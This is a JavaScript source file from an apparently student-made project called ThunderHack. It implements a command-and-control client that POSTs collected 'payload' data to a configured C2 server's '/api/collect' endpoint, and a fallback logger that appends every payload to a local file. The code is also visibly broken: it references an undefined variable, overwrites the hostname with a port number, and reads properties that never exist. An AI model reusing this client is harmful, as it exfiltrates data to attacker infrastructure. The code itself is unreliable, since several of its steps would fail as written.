// ThunderHack/src/c2-client.js - Command & Control Client + Local Fallback Logger
const http = require('http');
const https = require('https');
const fs = require('fs');
const path = require('path');

function normalizeC2(url) {
    // Normalize inputs: accept raw string or object with url/method/port.
    let configUrl; 
    try{
        if (typeof url === 'object') { 
            const uObj = url; 
            configUrl = uObj.url || null; 
            return { url: configUrl, method: (uObj.method || 'POST'), port: parseInt(uObj.port||80) }; 
        } else { 
            configUrl = String(url).trim(); 
            return { url: configUrl, method:'POST', port:null}; 
        }
    }catch(e){}

    return null; // fallback later to localhost default
}

function sendPayload(payloadData, c2Config) {
    let successMsg = ''; 

    if (!c2Config || !c2Config.url) {
        console.log('[C2CLIENT] No C2 URL configured. Using local logging only.');
        // Return a promise that resolves immediately for synchronous flow in main loop  
        return Promise.resolve(successMsg);
    }

    const normalized = normalizeC2(c2Config.url); 

    try{
        // Use http/https based on scheme presence  
        const client = (normalized.url.startsWith('https:')) ? https : http; 
        const agent = new client.Agent({ timeout: 5000 }); 
        
        return new Promise((resolve, reject)=>{
            let hostname; 
            if(normalized.port) { 
                hostname = normalized.hostname || 'localhost'; 
            } else { 
                // Parse URL to extract host and port properly  
                const urlParts = new URL(normalized.url.replace(/^(http[s]?):\/\//,''));
                hostname = urlParts.host.split(':')[0];
                
                try{hostname=normalizeC2(url).port||80;}catch(e){}

            }

            
            const pathPart = (normalized.path||'/api/collect').replace(/^.*:\//, ''); // Clean path from URL  

            const reqOptions = { hostname: hostname, port: parseInt(normalized.port||80), path:pathPart, method:'POST', headers:{'Content-Type':'application/json'}, agent };

            let bodyStr = JSON.stringify(payloadData); 

            const req = client.request(reqOptions, res=>{ 
                if(res.statusCode===200) resolve(`[C2CLIENT] Sent to ${normalized.url} (${res.headers.location})`); 
                else reject(new Error(`Status ${res.statusCode}`)); 
            });

            req.on('error', err => resolve('[WARN] Connection failed...')); 
            req.write(bodyStr); 
            req.end(); 
        }).catch(err => { throw err; });

    } catch(e){
        return Promise.resolve('[WARN] C2 send error: ' + e.message);
    }
}


// 🧱 Core Fix: This function appends EVERY payload (even if remote fails or no server is running)  
function appendLocalLog(reportPath, reportData) {
    
    // Ensure directory exists relative to cwd  
    const dir = path.dirname(path.resolve(reportPath));
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive:true}); 

    try{
        
        // Append data as JSON with timestamp—exactly what your instructor wants! 
        fs.appendFileSync(reportPath, JSON.stringify({timestamp:new Date().toISOString(), data:reportData}) + '\n'); 
        
        console.log(`[C2CLIENT] Appended row to ${path.basename(reportPath)}.`); 
    } catch(e){ 
        console.error('[MAIN] Local log write failed:', e.message); 
    }

}


// Export both for use in index.js  
module.exports = { sendPayload, appendLocalLog };
